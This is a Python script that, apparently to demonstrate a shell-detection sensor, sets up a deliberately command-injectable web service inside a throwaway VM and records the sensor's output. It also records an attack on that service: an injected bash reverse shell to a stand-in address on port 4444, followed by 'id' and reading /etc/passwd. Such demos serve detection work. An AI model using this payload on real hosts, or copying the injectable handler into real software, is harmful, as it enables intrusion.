# @file record.py
# @brief Inside a throwaway virtual machine: attacks a web service that has a command injection, next to the sensor,
#        and writes down what the two terminals show and when. render.py makes a picture of it.
# @author Santiago Caicedo
#
# Usage: record.py sensor recording.json

import http.server
import json
import os
import re
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request

ATTACKER, VICTIM = "192.0.2.10", "192.0.2.20"
INJECTION = f"localhost; bash -c 'bash -i >& /dev/tcp/{ATTACKER}/4444 0>&1'"
SERVICE_USER = 33

start = 0.0
shown: list[dict] = []


def show(pane: str, text: str) -> None:
    """Note down that a terminal shows a piece of text now."""
    shown.append({"at": round(time.monotonic() - start, 3), "pane": pane, "text": text})


class Service(http.server.BaseHTTPRequestHandler):
    """A page that tells whether a host answers, and that hands its name to a shell."""

    def do_GET(self) -> None:
        host = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)["host"][0]
        subprocess.run(f"echo checking {host}", shell=True, stdin=subprocess.DEVNULL, capture_output=True, check=False)
        self.send_response(200)
        self.end_headers()

    def log_message(self, *_: object) -> None:
        """Say nothing."""


def serve() -> None:
    """Run the service, as the user that web servers have."""
    os.setgid(SERVICE_USER)
    os.setuid(SERVICE_USER)
    os.chdir("/")
    http.server.HTTPServer((VICTIM, 8000), Service).serve_forever()


def follow(sensor: subprocess.Popen) -> None:
    """Show what the sensor prints."""
    for line in sensor.stdout:
        show("sensor", line.decode())


def attack() -> None:
    """Wait for the shell, and use it."""
    listener = socket.create_server((ATTACKER, 4444))
    show("attacker", f"# listening on {ATTACKER}, port 4444\n")
    time.sleep(1.5)
    show("attacker", f"# GET /ping?host={INJECTION}\n")
    url = f"http://{VICTIM}:8000/ping?host=" + urllib.parse.quote(INJECTION)
    threading.Thread(target=urllib.request.urlopen, args=(url,), daemon=True).start()
    shell, peer = listener.accept()
    show("attacker", f"# connection from {peer[0]}\n")

    def read() -> None:
        while data := shell.recv(4096):
            text = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]", "", data.decode(errors="replace")).replace("\r", "")
            # The two complaints of a shell that has no terminal are left out.
            lines = [x for x in text.splitlines(True) if "job control" not in x and "process group" not in x]
            if lines:
                show("attacker", "".join(lines))

    threading.Thread(target=read, daemon=True).start()
    time.sleep(2.5)
    for command in ("id", "head -2 /etc/passwd", "exit"):
        shell.sendall(command.encode() + b"\n")
        time.sleep(1.5)


def main() -> None:
    """Set the scene, attack and write the recording."""
    global start
    with open("/proc/cmdline", encoding="ascii") as file:
        if "9p" not in file.read():
            raise SystemExit("this is not the throwaway guest of vimto")
    sensor_path, recording = sys.argv[1:]
    subprocess.run(["ip", "link", "set", "lo", "up"], check=True)
    for address in (ATTACKER, VICTIM):
        subprocess.run(["ip", "address", "add", f"{address}/32", "dev", "lo"], check=True)
    # What goes to the attacker leaves from the address of the victim.
    route = ["local", ATTACKER, "dev", "lo", "table", "local", "src", VICTIM]
    subprocess.run(["ip", "route", "replace", *route], check=True)
    subprocess.run(["hostname", "shop"], check=True)
    os.environ.clear()
    os.environ.update(PATH="/usr/sbin:/usr/bin:/sbin:/bin", LANG="C", HOME="/nonexistent", TERM="dumb")

    service = os.fork()
    if service == 0:
        serve()
    sensor = subprocess.Popen([sensor_path, "run"], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
    time.sleep(5)
    start = time.monotonic()
    show("sensor", "# shellwatch run\n")
    threading.Thread(target=follow, args=(sensor,), daemon=True).start()
    attack()
    with open(recording, "w", encoding="utf-8") as file:
        json.dump(shown, file, indent=1, ensure_ascii=False)
        file.write("\n")


main()
sys.stdout.flush()
os._exit(0)
